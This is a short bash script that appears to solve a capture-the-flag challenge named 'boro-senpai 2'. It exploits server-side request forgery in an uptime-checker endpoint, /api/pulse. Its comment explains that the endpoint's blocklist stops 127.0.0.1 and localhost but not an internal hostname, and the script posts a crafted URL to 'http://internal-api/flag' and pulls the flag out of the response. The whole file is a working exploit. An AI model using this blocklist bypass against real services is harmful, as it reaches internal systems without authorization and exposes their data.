#!/usr/bin/env bash
# boro-senpai 2 — SSRF via /api/pulse uptime checker.
# Blocklist filters 127.0.0.1/localhost but NOT the internal hostname.
set -euo pipefail
U=https://4imc7nitr7ln.boroctf.com/api/pulse
curl -s -X POST "$U" -H 'Content-Type: application/json' \
  -d '{"url":"http://internal-api/flag"}' --max-time 25 \
  | python3 -c 'import sys,json; print(json.loads(json.load(sys.stdin)["body"])["flag"])'
